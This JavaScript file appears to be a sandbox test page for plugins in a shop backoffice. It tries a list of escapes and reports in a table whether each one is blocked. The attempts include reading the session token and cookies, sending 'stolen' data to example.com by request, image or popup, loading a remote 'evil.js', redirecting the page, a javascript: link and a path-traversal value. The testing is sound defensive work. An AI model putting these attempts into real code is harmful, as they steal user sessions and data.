const later = (ms, v) => new Promise((ok) => setTimeout(() => ok(v), ms));
const load = (make) => new Promise((ok, no) => { const e = make(); e.onload = () => ok("loaded"); e.onerror = () => no(new Error("refused")); document.body.append(e); });
const ATTEMPTS = {
  "read your session (localStorage)": () => localStorage.getItem("openshop.token"),
  "read the backoffice's page": () => parent.document.title,
  "read its cookies": () => document.cookie,
  "ask the server for the orders": () => fetch("/api/orders"),
  "send data to another site with a request": () => fetch("https://example.com/?stolen=1"),
  "send data to another site with an image": () => load(() => Object.assign(new Image(), { src: "https://example.com/pixel.gif?stolen=1" })),
  "load a script from another site": () => load(() => Object.assign(document.createElement("script"), { src: "https://example.com/evil.js" })),
  "open a window": () => { if (!window.open("https://example.com/?stolen=1")) throw new Error("refused"); },
  "take the whole page somewhere else": () => { top.location.href = "https://example.com/"; },
  "call an action the manifest doesn't list": () => openshop.call("notListed"),
  "send you to a dangerous link or another screen": async () => { openshop.openLink("javascript:alert(1)"); openshop.openRecord("order", "../../team"); await later(300); if (document.hidden) return; throw new Error("ignored"); },
};
(async () => {
  for (const [what, attempt] of Object.entries(ATTEMPTS)) {
    let result;
    try { await attempt(); result = "IT WORKED"; } catch (e) { result = "blocked"; }
    const tr = document.createElement("tr"), a = document.createElement("td"), b = document.createElement("td"), pill = document.createElement("span");
    a.textContent = what; pill.textContent = result; pill.className = `pill ${result === "blocked" ? "ok" : "bad"}`; b.append(pill); tr.append(a, b); document.getElementById("rows").append(tr);
  }
})();
